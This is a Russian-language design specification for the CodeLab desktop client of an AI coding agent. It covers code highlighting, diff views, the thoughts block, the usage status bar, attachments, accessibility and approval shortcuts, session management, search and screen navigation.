Кеш — LRU на 256 записей у каждого экземпляра `CodeLabCodeHighlighter` и общий экземпляр `CodeLabCodeHighlighter.shared` для ленты; ключ — `(language, hash(code))`, а запись хранит и сам код и сверяет его при попадании: коллизия хеша не подставит чужие токены. Повторное построение строки, например после прокрутки, не запускает токенизацию снова. Язык берётся из info-строки блока. Языки — 55 грамматик `LanguageRegistry(allLanguages)` `val_highlight` с их псевдонимами, без учёта регистра; `plaintext` и `generic` (а значит и `text`) не подсвечиваются; неизвестный язык или его отсутствие — без подсветки; автоопределения нет (у `val_highlight` оно есть — не используется). Классы — по корню области `val_highlight`: `comment` → comment; `string`, `regexp` → string; `number` → number; `keyword`, `literal` → keyword; `type` → type; `function` → function; `variable`, `property` → variable; `operator` → operator; `attribute`, `tag`, `meta` → attribute; прочее — обычный текст. Сбой движка — пустой список токенов (код без цвета) и `FlutterError.reportError` только с языком и типом исключения, без текста кода (`AGENTS.md` §12, §16).

Палитра: `CodeLabCodeTheme` — `ThemeExtension` в `FluentThemeData.extensions`; палитра, зарегистрированная приложением, побеждает встроенную. Фон блока — `solidBackgroundFillColorBase` с наложенным `cardBackgroundFillColorSecondary`: непрозрачный, потому что полупрозрачный фон scaffold Fluent в тёмной теме давал белый фон под кодом. Цвета классов — из ролей и акцентов Fluent (`lighter` в тёмной теме, `darker` в светлой); если контраст на фоне ниже 4,7, лёгкость цвета сдвигается шагом 0,025 до контраста ≥ 4,7, так что требование 4,5:1 (DSK-19) выполняется по построению (решение Q4). Темы `val_highlight` не используются. Палитра выбирается по `FluentTheme.brightness`. Шрифт: системный
моноширинный список (`SF Mono`, `Menlo`, `Consolas`, `monospace`); шрифты JetBrains Mono
(`gpt_markdown`) и Latin Modern (`val_latex_flutter`) попадают в сборку с пакетами и указаны в
`THIRD_PARTY_NOTICES.md`.

**A5. Diff.** Источник — `ToolDiffContent.diff` (`DiffView`, §12.1.3): `displayPath`, `change`
(`created | modified | deleted`), `hunks` (`DiffHunk` из `DiffLine` с `DiffOp`, номерами строк и
`noNewlineAtEnd`), счётчики `added`/`removed` и `limited` (`DiffLimitReason`). Hunks строит
`LineDiff` в kit; десктоп выбирает форму и объём.

1. Форма. При `diffLayout == auto` выбирается side-by-side, если ширина строки ленты
   (`LayoutBuilder`) ≥ 960 px, иначе unified. Ручной выбор в заголовке diff сохраняется в
   `TranscriptViewCubit` для текущего запуска. В side-by-side удалённые и добавленные строки
   одного блока изменений ставятся рядом по порядку; лишние строки одной стороны получают пустую
   пару.
2. Объём зависит от `CodeLabViewMode`: `summary` — одна строка `displayPath  +added −removed`; `normal` — предпросмотр
   (первые 2 hunk, не больше 20 строк); `verbose` — полностью, но не больше 300 строк inline.
3. Большой diff (> 300 строк во всех hunks или > 512 КиБ текста) всегда свёрнут: показываются
   сводка, путь и первые 20 строк с кнопкой «Показать полностью» (`diff-open-full-<id>`).
   Кнопка открывает `AcpDiffViewerDialog` с виртуализированным `ListView.builder` по строкам.
4. Подсветка внутри diff — по расширению пути (тот же `CodeLabCodeHighlighter`), и только когда весь
   diff попадает в лимит фоновой токенизации из A4. Цвет фона строки — `CodeLabTone.success` и `CodeLabTone.danger`
   с прозрачностью из темы. Знаки `+` и `−` в поле номеров строк показываются всегда, поэтому
   цвет не единственный носитель смысла.
5. `change == created` показывается как «новый файл, N строк» (`N = added`) и далее теми же
   правилами; `deleted` — «файл удалён, N строк» (`N = removed`). Ограниченный diff (VIEW-5):
   `limited == binary` — «бинарный файл изменён» без строк; `tooLarge` — сводка «файл переписан:
   +N −M строк (diff не показан)» без предпросмотра и без диалога (hunks пусты); `budgetExceeded`
   — единственный блок «середина заменена целиком» с отметкой «diff упрощён: показана замена
   целиком». Частичный diff никогда не подаётся как полный.
6. Карточка одобрения (D-02) для правки использует `AcpDiffView` в режиме `preview` вместо
   текстового `diffSummary`. Кнопки и горячие клавиши карточки не меняются.

**A6. Мысли.** `AcpThoughtRow` рисуется блоком, отличным от ответа: приглушённый текст
(`CodeLabTextRole.caption`), левая пунктирная полоса, иконка и заголовок «Размышления».

1. Пока `streaming == true`, блок раскрыт и показывает последние 6 строк, с заголовком
   «Размышляет… N с». Таймер в заголовке тикает раз в секунду и перестраивает только заголовок.
2. Когда поток закончился, блок сворачивается до заголовка «Размышления · N с» без анимации,
   чтобы лента не прыгала у читающего пользователя. Исключения: пользователь уже вручную
   раскрыл или свернул этот блок (`expansionOverrides[id]` побеждает), или включён
   `CodeLabViewMode.verbose` (раскрыт по умолчанию).
3. В раскрытом законченном блоке текст выводится как есть, без разбора markdown (kit мысли не
   размечает, §12.1.2, шаг 7), с переносом строк. Если текст длиннее 4000 символов, видны первые
   4000 и кнопка «Показать всё».
4. Мысли не попадают в «Копировать ответ» и не подсвечиваются как ответ. При `summary` блок
   остаётся одной строкой заголовка.

**A7. Статус чата и usage.** `CodeLabSessionStatusBar` стоит строкой под композером показываемой
сессии (`state.activeSessionId != null`; на стартовом экране строки нет), слева направо: модель ·
режим · токены хода · стоимость · контекст (`Wrap`: в узком окне сегменты переносятся).

Источник — `SessionView.usage` (`UsageView`, §12.1.5) и опции сессии; данные строки собирает
функция `sessionStatusDataOf` в `ui_mappers.dart`, числа форматируют функции kit
`usage_format.dart` (D24), своих правил формата и суммирования у app нет. `SessionStatusBar` и
`StatusBarProjector` из §12.1.1 change `add-usage-extension` не вводит (D8).

| Сегмент (ключ) | Источник | Неизвестно |
|---|---|---|
| модель | `modelLabelOf`: опция категории `model`, подпись — `name` выбранного значения, иначе `currentValue` | поле скрыто |
| режим | `modeLabelOf`: то же для категории `mode` | поле скрыто |
| токены хода (`status-bar-usage`) | `usage.lastTurn.tokens`: `<вход> → <выход>`, вход — `usageInputTokens` (`input + cacheRead + cacheWrite`); `~` перед входом при `noUsage` или `beforeLoad` хода | `unknown` — «usage: —» с подсказкой `agent does not report usage`; нет снимка хода или все счётчики хода `0` — сегмента нет |
| стоимость (`status-bar-cost`) | `usage.lastTurn.cost` и `usage.session.cost` (`Money`): `<ход> · session <сессия>`; `~` перед суммой при любой причине `partial` её агрегата | цена хода неизвестна — `— · session $X`; неизвестны обе — `—` с подсказкой `price unknown`; цены сессии нет — только стоимость хода; нет снимка хода и цены сессии — сегмента нет |
| контекст (`status-bar-context`) | `usageContextOf(usage.context)`: `<N>% context`, ` · compaction soon` при `compactionSoon`; тон по уровню kit: `warning` от 80 %, `danger` от 95 % | без `size` и при `used = 0` — сегмента нет |

`gitBranch` и `queued` статус-бар десктопа не показывает: очередь видна в своей панели (R-18),
ветка — вне объёма D-09.

Данные usage приходят от агента уведомлением расширения `_codelab/session/usage` (L-11, change
`add-usage-extension`, D11; §12.1.5). Состояния: `unknown` — «usage: —»; `awaiting` (агент объявил
usage, снимков нет) — сегментов usage нет, при статусе сессии `running` или `cancelling` вместо них
крутится `CodeLabProgressIndicator` (D23 Т9 п. 2: отмена — ещё не исход хода, снимок `turn` может
прийти до ответа `cancelled`); `reported` — значения, индикатора нет, между шагами числа хода
обновляются на месте. Без расширения поля остаются в состоянии «неизвестно» и никогда не
превращаются в нули (VIEW-6, DSK-11). Подпись: `12.3k → 1.2k  $0.042 · session $1.20  62% context`;
числа — по D24 (§12.1.5, п. 4b): точка, без локали, деньги от 0,01 — два знака, меньше — две
значащие цифры; `USD` — префикс `$`, иная валюта — суффикс (`12.34 EUR`). Подсказка
`status-bar-usage` — первая строка `input N · output N · cache read N · cache write N` и
` · reasoning N`, если `reasoning` известен; при непустом `partial` хода — вторая строка
`approximate: <причины>` в порядке `noUsage`, `noPrice`, `beforeLoad` с текстами
`agent sent no usage for some steps`, `price unknown for some steps`,
`before the session was loaded` (D23 Т9 п. 1). У `status-bar-cost` своей подсказки причин нет:
если токены хода скрыты нулями (отмена на первом шаге без usage провайдера, D26), «~» видна
только у стоимости — решение пользователя 2026-11-17, Q20 (а). Клик по строке открывает панель
Usage дока и делает её активной (A17; change `add-desktop-usage-pane`, D6, решение пользователя
Q10 (а)): строка кликабельна (курсор-рука, фокус, Enter и Space), только пока панель Usage
доступна; повторный клик панель не закрывает. Без доступной панели строка некликабельна.

После загрузки сессии агент CodeLab (change `add-usage-ledger`, D8) шлёт снимок `trigger: "load"` с
полной суммой сессии без `beforeLoad`: до первого хода строка показывает `— · session $X` без «~»
(снимка хода ещё нет). `beforeLoad` и «~» от него остаются только для других или старых агентов.
Панель Usage (экран 17, A17, change `add-desktop-usage-pane`) берёт историю ходов, шагов и моделей из
`SessionView.usageLedger` (§12.1.5, п. 3a), а подпись шага — из транскрипта по `toolCallIds`.

Обновление: снимок usage меняет только `SessionView` (новая ревизия без нового `AcpSession`), поэтому
`ActiveSessionCubit` подписан на `SessionHandle.view` показываемой сессии и пересчитывает только
данные строки; подписка одна, переподписка при смене сессии, отмена при `showMissing` и в `close`
(D23 Т1, `AGENTS.md` §9).

**A8. Вложения.**

```mermaid
sequenceDiagram
    participant U as "Пользователь"
    participant Z as "ComposerDropZone и CodeLabPromptComposer"
    participant C as "ComposerCubit"
    participant I as "AttachmentIntake"
    participant K as "codelab_client_core"
    U->>Z: "перетаскивает файлы или Cmd+V или кнопка"
    Z->>C: "addPaths или pasteFromClipboard или pickFiles"
    C->>I: "readPaths"
    I-->>C: "IntakeAccepted или IntakeRejected"
    C->>K: "PromptContentBuilder.build по promptCapabilities"
    K-->>C: "PromptContentPlan: виды вложений и предупреждения"
    C-->>Z: "чипы с видом доставки и предупреждениями"
    U->>Z: "Отправить"
    Z->>C: "submit"
    C->>K: "SessionHandle.send с attachments"
    K->>K: "тот же PromptContentBuilder.build, блоки в session/prompt"
```

1. Источники. (a) Drag&drop — `ComposerDropZone` над всей колонкой ленты и композера. Во время
   перетаскивания выставляется `isDropHovering`, композер подсвечивается рамкой `accentColor`. Плагин
   отдаёт только пути, которые сразу уходят в `ComposerCubit.addPaths`. (b) Вставка: Cmd/Ctrl+V
   в поле композера вызывает `onPasteAttachment`. Если `ClipboardAttachmentReader` вернул
   изображение (`ImageAttachment`) или файлы (`FileAttachment(origin: clipboard)`), они
   становятся вложениями. Иначе выполняется штатная вставка текста. (c) Кнопка «Прикрепить»
   (`composer-attach-button`) → `AttachmentIntake.pickFiles` (`file_selector.openFiles`, уже есть
   в app).
2. Нормализация в `AttachmentIntake`. Путь приводится к realpath с разрешением символических
   ссылок; папки и нечитаемые файлы отклоняются сразу, с причиной. Остальное — `FileAttachment`
   (`origin: drop` или `flag` для кнопки). Тип по сигнатуре (`png/jpeg/gif/webp`), размер и
   решение «встроить или сослаться» принимает kit (§12.1.7, шаги 3–4) через порт
   `AttachmentFiles`; чтение асинхронное, вне кадра, и большие файлы не читаются целиком, если
   они уйдут ссылкой.
3. Лимиты — `AttachmentLimits` kit (§12.1.1): до 10 вложений на промпт; изображение до 5 МиБ;
   встраиваемый текстовый ресурс до 256 КиБ и только в UTF-8; суммарное встраиваемое содержимое
   промпта до 20 МиБ. Файл сверх лимита встраивания уходит `resource_link`, на чипе —
   `downgradedBySize` («отправится ссылкой»). Вставленное изображение без файла сверх 5 МиБ —
   `notSent` + `tooLarge`: чип не создаётся, показывается уведомление, потому что понижать его не
   до чего. Одиннадцатое вложение `ComposerCubit` не добавляет (`tooMany`, уведомление).
4. Вид доставки чипа — `plan.attachments[i]` из `PromptContentBuilder.build`; ту же функцию
   с теми же аргументами вызывает `SessionHandle.send` при отправке, поэтому чип показывает то,
   что реально уйдёт (VIEW-13). `ComposerCubit` пересчитывает план при изменении списка
   вложений и при смене `promptCapabilities` (смена агента, переподключение); текст черновика на
   план вложений не влияет и пересчёта не вызывает. Без `promptCapabilities.image` изображение
   с файлом уходит `resource_link` с пометкой `imageNotSupported`, а без файла не отправляется.
   Без `embeddedContext` текстовый файл уходит `resource_link` (базовая возможность ACP). Если
   агент отклонил и `resource_link`, kit один раз повторяет промпт с путями текстом (`pathText`,
   §12.1.7, шаг 5) и добавляет `NoticeItem`.
5. Предупреждения на чипе (тон `warning`): `maybeSecret` («может содержать секреты» — имя
   совпадает с `.env*`, `*.pem`, `*.key`, `id_*`) отправку не блокирует. `outsideCwd` («вне папки
   проекта» — realpath не внутри `cwd` сессии) требует подтверждения (VIEW-8): при отправке
   `ComposerCubit` показывает окно «Отправить файлы вне папки проекта?» со списком путей;
   «Отправить» → `send(..., allowOutsideCwd: true)`, «Отмена» → промпт остаётся в композере.
   Для чипа план считается с `allowOutsideCwd: true`, чтобы показать вид доставки после
   подтверждения.
6. Чип показывает иконку или миниатюру (уменьшенную до 64 px копию, декодированную через
   `ui.instantiateImageCodec` с `targetWidth`), имя, размер (`PromptAttachmentView.bytes`), вид
   доставки и предупреждения. Удаление — кнопка на чипе или Delete/Backspace при фокусе на чипе.
7. Отправка: `SessionHandle.send(text, attachments: …, allowOutsideCwd: …)`. Если идёт ход,
   промпт с вложениями ставится в очередь (R-18) как `QueuedPrompt` с `attachments` и
   `allowOutsideCwd` (§12.1.1). Строка очереди показывает число вложений, а правка текста промпта
   в очереди вложения сохраняет. После успешной передачи в kit вложения композера очищаются
   вместе с черновиком. При ошибке до отправки они остаются.

**A9. Доступность и клавиатура.**

* Каждая строка ленты — `Semantics(container: true)` с ролью в подписи: «Вы», «Ответ агента»,
  «Размышления», «Инструмент: <метка> <деталь>, <статус>» (из `ToolRowView` и
  `ToolCallStatusView`). Блок мыслей и свёрнутый diff — кнопки
  `Semantics(button: true, expanded: …)`. Enter или Space переключает их.
* Строки diff получают подписи «добавлено: …» и «удалено: …»; поле номеров с `+`/`−` видно
  всегда.
* Поток не озвучивается по chunk. `liveRegion` есть только у статуса хода («ответ завершён»,
  «ожидает одобрения»).
* Статус-бар: подписи «Стоимость хода …», «Использование неизвестно», «Контекст заполнен на
  N процентов».
* Фокус: `FocusTraversalGroup` для ленты, композера и чипов. В ряду чипов работают стрелки
  влево и вправо. Backspace в пустом поле переводит фокус на последний чип. Существующие
  сочетания не переназначаются: Cmd/Ctrl+K — палитра, Esc — отмена, Cmd/Ctrl+Enter — отправка,
  Alt+←/→ — кадры панели Protocol (DSK-18). Удаление чипа делается простым Delete/Backspace, а не Cmd+Backspace:
  Cmd/Ctrl+Backspace в поле — удаление слова или строки.
* Фокус одобрения: полоса решения не забирает фокус сама (`autofocus` нет). Фокус попадает в неё
  клавишей Tab или Cmd/Ctrl+Shift+A «Go to approval»: сочетание прокручивает ленту к полосе и
  фокусирует саму полосу, а не кнопку. После ухода полосы фокус возвращается в композер,
  следующее одобрение фокус сам не получает (change
  [`fix-approval-focus`](../../../../openspec/changes/archive/2026-11-20-fix-approval-focus/design.md), D1–D5).
* Ответ с клавиатуры (решение пользователя 2026-11-20, по образцу Zed): с любого места рабочего
  места, включая композер, самому раннему ожидающему одобрению активной сессии. macOS: ⌘Y —
  `allow_once`, ⌥⌘Y — `allow_always`, ⌥⌘Z — `reject_once`, ⌥⇧⌘Z — `reject_always`; Windows и Linux:
  Alt+Shift+Y, Alt+Shift+Q, Alt+Shift+X, Alt+Shift+W (Ctrl+Z и Ctrl+Shift+Z остаются правкой текста, Ctrl+Y не занят, Ctrl+Alt —
  это AltGr); Alt+Shift+буква отвечает, только если Alt и Shift зажаты не меньше 150 мс до буквы —
  защита от наложения на смену раскладки. Невидимый запрос первое нажатие только показывает; запрос, ставший активным
  меньше 500 мс назад или только что показанный нажатием, не отвечает; автоповтор не отвечает. Из настроек, диалогов (в том числе
  встроенного диалога корня диска), палитры и терминала сочетания не действуют. Локальных клавиш у полосы нет: Cmd/Ctrl+Enter — только
  отправка (change `fix-approval-focus`, D14, D15).
* Контраст палитр подсветки и фонов diff — не ниже 4,5:1 к фону темы. Масштаб текста ОС
  учитывается, размеры в логических пикселях не фиксируются.

**A10. Управление сессиями (после MVP, S-06…S-09, D-10; agent-core-architecture §17.6.11).**
Логика — в `SessionHandle` kit (§12.1.1); app только рисует и вызывает методы.

* Контекстное меню сессии в сайдбаре: «Rename» (поле ввода, `SessionHandle.rename`; ошибка
  `invalidTitle` — под полем) и «Fork» (`fork()` от листа; новая сессия открывается вкладкой).
  Новый заголовок приходит `session_info_update` и во все открытые окна этой сессии.
* «Rewind to here» — на наведении сообщения пользователя с `recordId`: сначала
  `rewind(recordId, dryRun: true)`, затем диалог-предупреждение со списком файлов, которые **не**
  будут восстановлены, и пометкой о прочих эффектах; «Rewind» → `rewind(...)`, перезагрузка
  транскрипта, исходный текст сообщения — в композер. Без `recordId` (агент без `sessionTree`)
  пункта нет.
* Панель веток: список `branches()` (превью, число сообщений, время, метки; активная выделена);
  клик — `switchBranch(tipId)`; ответ с `filesNotRestored` показывается уведомлением ленты.
  `branchChanged` в `session_info_update` → kit перезагружает сессию (`session/load`).
* Режим только чтения: при `access == ReadOnlyAccess` над композером баннер
  `Read-only: this session is open in <profile>. Fork to continue here.` с кнопками «Fork» и
  «Try again» (повторный `session/load` с `openMode: "write"`); композер выключен. Сессия CLI
  открывается через профиль `ws://` того же агента: сайдбар показывает отметку `lease`, а
  `session/load` подключает app вторым клиентом (D-10).

**A11. Steering (после MVP, C-03; agent-core-architecture §17.7.6).**

* Во время хода кнопка отправки — разделённая: основное действие «В очередь» (Enter),
  дополнительное «Направить» (Cmd+Shift+Enter на macOS, Ctrl+Shift+Enter на остальных:
  Cmd/Ctrl+Enter — отправка, A9) — `SessionHandle.steer`. Без
  `agentCapabilities._meta.codelab.steering` вторая часть кнопки скрыта. Настройка
  app `codelab.input.enter_while_running` (`queue` | `steer`, `shared_preferences`, §12.6.1;
  не ключ `cli.yaml`) меняет действия местами.
  Строка этой настройки на странице «Settings › General» (§12.4.9) появится с change steering
  (C-03): до него Enter во время хода только ставит сообщение в очередь, и строка с одним
  вариантом ничего бы не меняла (change
  [`add-app-general-page`](../../../../openspec/changes/archive/2026-11-20-add-app-general-page/design.md), D8;
  решение пользователя Q1, 2026-11-19).
* Панель очереди (R-18): у каждой строки рядом с «Отправить сейчас» (отмена хода) — «Направить»
  (без отмены), `PromptQueue.steer(id)`.
* Ожидающее steering (`SessionView.pendingSteers`) — полупрозрачный пузырь над композером с фазой
  («ждёт конца инструментов», «ждёт ответа на разрешение», «ждёт ответа модели»); доставленное —
  пузырь пользователя с меткой «во время хода» на своём месте ленты; возвращённое — снова строка
  очереди с заметкой.

**A12. Поиск и фильтр сессий (после MVP, D-17; логика — kit, §12.6.12; агент —
agent-core-architecture §17.6.17).** App ничего не фильтрует и не ищет сам: `SessionSearchCubit`
передаёт запрос в `SessionSearch` kit и превращает `SessionSearchView` в строки `codelab_ui`.

```dart
// apps/codelab_desktop/lib/features/workbench/application/session_search_cubit.dart
final class SessionSearchState {
  final String text;                            // поле ввода
  final AcpSessionDateFilter date;              // all | today | week | range(from, to)
  final AcpSessionSearchScope scope;            // thisProject | allProjects
  final SessionSearchUiStatus status;           // inactive | filtering | searchingText | done | textFailed(message)
  final List<AcpSessionSearchRowData> rows;     // пусто при inactive
  final bool titlesOnly;                        // !SessionSearchView.textSearchAvailable
  final bool moreAvailable;
}
```

1. **Поле.** Над `CodeLabSessionSidebar` — `AcpSessionSearchField`: `TextBox` с иконкой поиска и
   кнопкой очистки; ряд фильтров `All · Today · 7 days · Range…` (Range — два `DatePicker`,
   `from > to` подсвечивает поле и не отправляет запрос); переключатель
   `This project | All projects`. Фокус — Cmd+Shift+F на macOS, Ctrl+Shift+F на остальных
   (новое сочетание, существующие по DSK-18 не меняются). Esc в фокусированном поле очищает его,
   в пустом — возвращает фокус композеру; вне поля Esc сохраняет прежний смысл.
2. **Склейка.** `SessionSearch` создаётся `workspace.openSessionSearch()` при первом вводе и
   закрывается в `close()` Cubit-а (AGENTS.md §9). Ввод склеивается 250 мс: заголовочный фильтр
   kit отрабатывает по загруженным сводкам, текстовый поиск — после склейки (§12.6.12, шаг 5).
   Пустой текст и `All` → `inactive`: сайдбар показывает обычный список сессий (R-21 без
   изменений).
3. **Результаты** — `AcpSessionSearchResults` вместо списка: строка — заголовок с подсветкой
   терминов (фон `selection` и жирный — не только цвет), время, при `All projects` — имя папки;
   под ней до двух сниппетов (роль, текст с подсветкой; сниппет вне активной ветки — пометка
   «earlier branch»). Подпись под полем при `titlesOnly` —
   «Titles only — the agent does not support text search»; `textFailed` — «Text search failed:
   <message>» (результаты по заголовку остаются); `moreAvailable` — кнопка «Load more»
   (`loadMore`); пусто — «No sessions match». Число найденных объявляется `Semantics(liveRegion)`.
4. **Открытие.** Клик по строке — `activate` уже открытой сессии или `loadSession(id, cwd:
   row.cwd)` (папка сессии, не текущий проект). Клик по сниппету — то же и, если транскрипт
   содержит элемент с этим `recordId` (агент объявил `sessionTree`, §17.6.10), прокрутка к нему
   с кратковременной подсветкой; иначе только открытие.
5. **Ключи тестов:** `session-search-field`, `session-search-clear`,
   `session-search-date-<all|today|week|range>`, `session-search-scope`,
   `session-search-row-<sessionId>`, `session-search-snippet-<sessionId>-<recordId>`,
   `session-search-load-more`, `session-search-titles-only`.
6. Запрос, фильтр и область — UI-состояние окна: в `shared_preferences` и в kit они не
   сохраняются.

**A13. Карта экранов и навигация.** Экраны переключает состояние приложения, а не пакет
маршрутизации: навигация — часть application state (AGENTS.md §8), а новая библиотека для
задачи, которую решает существующий state management, не добавляется (AGENTS.md §4). Текущий
экран выбирает `NavigationCubit`, `CodeLabAppWidget` рисует экран по его состоянию.

```dart
// apps/codelab_desktop/lib/app/navigation/app_destination.dart
sealed class AppDestination {}
final class BootDestination extends AppDestination {}              // 08, §12.4.7
final class OnboardingDestination extends AppDestination {}        // 07, D-11
final class ProjectPickerDestination extends AppDestination {}     // 11, R-22
final class WorkbenchDestination extends AppDestination {          // 01 — единственный хаб
  final List<SessionId> visibleSessions; // 1 или 2: одна сессия или split view (29)
  final SessionId focusedSession;        // к ней привязаны панели инструментов
  final bool sidebarCollapsed;           // Cmd/Ctrl+B
  final ToolDockState dock;              // открытые панели инструментов, разбиение, ширина
  final WorkbenchOverlay? overlay;       // palette (12) | sessionHistory (14) | shortcuts (27)
}
final class ToolDockState {
  final List<ToolPane> open;             // files | diff | terminal | plan | timeline | agents | usage | branches | protocol
  final ToolPane? lower;                 // вторая панель под первой (разбиение дока по вертикали)
  final double width;                    // CodeLabResizeHandle, shared_preferences
}
final class SettingsDestination extends AppDestination { final SettingsPage page; }  // §12.4.9
```

Иерархия вводится по экранам, каждая ветка — вместе со своим экраном. `add-app-settings-shell` вводит `NavigationCubit`,
`WorkbenchDestination`, `SettingsDestination` (с `returnTo` — сессией, к которой ведут Esc и «Back»),
сочетание Cmd/Ctrl+, и кнопку «Settings» сайдбара (design.md этого change, D1, D2). В этом change
`WorkbenchDestination` без полей — поля из листинга выше появляются вместе со своими экранами, —
а `SettingsDestination(page, {returnTo})` несёт страницу и id сессии возврата (`String?`).
Переходы — `NavigationCubit.openSettings({page, required source})`, `selectSettingsPage(page)` и
`back({toSession})`; последняя страница хранится slug-ом в `codelab.settings.last_page`
(`apps/codelab_desktop/lib/app/navigation/`).
Ветку `OnboardingDestination` (без полей: шаг — состояние `OnboardingCubit`) вводит change
[`add-app-onboarding`](../../../../openspec/changes/archive/2026-11-21-add-app-onboarding/design.md) (D1; решение пользователя
2026-11-20, Q1). `add-app-navigation-shell` добавляет остальные ветки (`Boot`, `ProjectPicker`, оверлеи
workbench) и сочетания шага 3 вместе с их экранами. Пустых веток «на вырост» нет (AGENTS.md §13).

0. **Раскладка рабочего места** (идея — Claude desktop, собрано из виджетов `fluent_ui`):

   | Зона | Виджеты `fluent_ui` | Что в ней |
   |---|---|---|
   | шапка | `NavigationAppBar`, `AutoSuggestBox`, `CommandBar` из `ToggleButton` | палитра Cmd/Ctrl+K; переключатели панелей инструментов; состояние соединения |
   | слева — сессии | панель `NavigationView` (`open`, `compact`, `minimal` по ширине), `PaneItemExpander`, `PaneItem` с `InfoBadge` | «New session», поиск (A12), раздел «Pinned», сессии **всех** проектов, сгруппированные по проекту (S-18), со статусами R-21; «Open folder…» (11); в подвале Settings. Сайдбар сворачивается (Cmd/Ctrl+B) |
   | центр — сессии | собственный `CodeLabSessionArea`: одна панель сессии или две рядом (split view, 29) с `CodeLabResizeHandle` между ними | у каждой панели сессии своя шапка (заголовок, проект, режим, `CommandBar`: Rename, Fork, «Open to the side», More), лента и композер со статус-баром |
   | справа — панели инструментов | собственный `CodeLabToolDock`: `TabView` открытых панелей, разбиение по вертикали на две, `CodeLabResizeHandle` по левому краю | Files (D-13), Diff (правки сессии, D-07), Terminal (A16), Plan (R-19), Timeline (A14), Agents (A15), Usage (D-09), Branches (A10), Protocol (R-23) |

   Панели инструментов привязаны к сессии в фокусе: Files открывается в её папке, Diff,
   Plan, Agents, Usage и Branches показывают её данные. Исключение — Terminal: его вкладки
   принадлежат папке проекта, а не сессии (A16, шаг 2). Каждая панель открывается независимо —
   переключателем в шапке, сочетанием или из палитры — и закрывается крестиком вкладки; набор
   открытых панелей, разбиение и ширина дока — UI-состояние окна (`shared_preferences`,
   `codelab.dock.*`). Вынос панели или сессии в отдельное окно в этой версии не делается:
   Flutter desktop не даёт нескольких окон без новой зависимости, а `platform-integration.md` §34
   требует сначала определить зависимости уровня окна (§11).
1. **Хаб.** Рабочее место (01) — единственный хаб. Любой экран открывается из него одним
   действием: пунктом сайдбара, переключателем панели инструментов, палитрой Cmd/Ctrl+K или
   сочетанием клавиш.
   Любая страница настроек — двумя: «Settings» в подвале сайдбара (или Cmd/Ctrl+,) → пункт
   навигации настроек. Esc и «Back» возвращают на рабочее место, к той сессии, с которой ушли. На самом рабочем месте без открытого оверлея Esc сохраняет смысл A9 — отмена хода.
2. **Экраны.**

   | № | Экран | Цели | Вход |
   |---|---|---|---|
   | 01 | рабочее место: сайдбар сессий по проектам, панель сессии, док панелей инструментов | D-01…D-09, R-18…R-21, S-18 | хаб |
   | 02 | идущий ход: мысли, очередь, steering | D-08, R-18, C-03 | состояние 01 |
   | 03 | панель Files: дерево папки сессии и предпросмотр | D-13 | переключатель Files, Cmd/Ctrl+Shift+E |
   | 04 | поиск и фильтр сессий | D-17, D-10 | поле над сайдбаром, Cmd/Ctrl+Shift+F (A12) |
   | 05, 05b, 10, 20–27 | страницы настроек | §12.4.9 | Cmd/Ctrl+, , подвал сайдбара |
   | 06 | мастер провайдера (`ContentDialog`) | L-24, U-17 | «Add provider», onboarding |
   | 07 | onboarding | D-11 | первый запуск |
   | 08 | сторож запуска | D-15 | старт app |
   | 09 | узкий макет (< 900 px) | D-21 | ширина окна |
   | 11 | выбор проекта и профиля подключения | R-22, U-06 | старт без проекта, «Open folder…» в сайдбаре, Cmd/Ctrl+O |
   | 12 | палитра команд | R-20, U-26, S-21 | Cmd/Ctrl+K, поле в app bar |
   | 13 | меню композера: режим, модель, effort, профиль агента, `/`, `@`, вложения, Queue / Steer | U-05, L-16, P-05, C-04, D-12, C-03 | кнопки строки композера |
   | 14 | история сессии: rename, fork, ветки, rewind, экспорт | S-06…S-08, S-21 | шапка панели сессии, контекстное меню сайдбара, панель Branches (A10) |
   | 15 | вопрос агента и одобрения `web_fetch` и критических шаблонов | T-22, T-13, P-07 | запрос агента |
   | 16 | панель Agents: субагенты (v1 — 1.0) и фоновые задачи | D-25, T-10, E-22 | переключатель Agents, палитра; чип в статус-баре — с доской (A15) |
   | 17 | панель Usage: usage и стоимость | D-09, L-29, C-13, C-15 | клик по статус-бару, переключатель Usage |
   | 18 | панель Protocol: виды Frames (кадры ACP) и Log (журнал app) для сессии в фокусе (change [`redesign-protocol-pane`](../../../../openspec/changes/archive/2026-12-07-redesign-protocol-pane/design.md), D1, D6) | R-23, E-16 | Cmd/Ctrl+Shift+I, палитра, `/logs` (вид Log) |
   | 19 | состояния соединения и ошибок хода | L-04, L-32, L-08, K-04, S-09 | значок соединения в app bar, уведомления ленты |
   | 28 | панель Terminal: терминал пользователя (A16) | D-28 | переключатель Terminal, Ctrl+`, палитра |
   | 29 | split view: две сессии рядом | R-21 | «Open to the side» в шапке сессии, Cmd/Ctrl+\\, перетаскивание сессии из сайдбара к краю |

3. **Сочетания.** Новые: Cmd/Ctrl+N — новая сессия; Cmd/Ctrl+O — выбор проекта;
   Cmd/Ctrl+B — свернуть или развернуть сайдбар; Cmd/Ctrl+\\ — открыть сессию сбоку (split
   view); панели инструментов: Cmd/Ctrl+Shift+E — Files, Cmd/Ctrl+Shift+D — Diff, Ctrl+` на всех
   платформах — Terminal (Ctrl+Shift+` — новая вкладка терминала; A16, шаг 2), Cmd/Ctrl+Shift+I —
   Protocol; повторное сочетание закрывает панель. Исключение — Ctrl+`: повторное нажатие из
   терминала возвращает фокус композеру, а панель закрывают переключатель или крестик вкладки дока
   (A16, шаг 2). Cmd/Ctrl+/ — список сочетаний (страница 27). Cmd/Ctrl+Shift+A — перейти к
   ожидающему одобрению активной сессии (A9; change
   [`fix-approval-focus`](../../../../openspec/changes/archive/2026-11-20-fix-approval-focus/design.md), D3). Существующие по DSK-18 не меняются.
   Сочетание входит в сборку вместе с экраном или действием, которое оно вызывает; до этого его
   нет ни в привязках, ни на странице 27. Активаторы всех привязок app и кита берутся из одного
   каталога `CodeLabShortcut` (`codelab_ui`, `atomics/`), и страница «Settings › Keyboard»
   строится из него же: новое сочетание добавляется строкой каталога, текстами строки в ARB и
   тестом привязки в том же change (change
   [`add-app-keyboard-page`](../../../../openspec/changes/archive/2026-11-20-add-app-keyboard-page/design.md), D2, D3).
4. **Палитра (R-20).** `CommandPaletteCubit` строит четыре группы: «Agent commands» — команды из
   `available_commands_update` с меткой источника (агент, MCP-prompt, skill, шаблон); выбор
   отправляет `session/prompt`, а `/compact` и `/plan` выполняют действие; «Session» — Rename,
   Fork, Rewind…, Export to Markdown, Copy as Markdown (S-21); «Go to» — каждый экран таблицы
   шага 2 с его сочетанием; «App» — Restart agent (U-26), Keyboard shortcuts, смена темы (D-20).
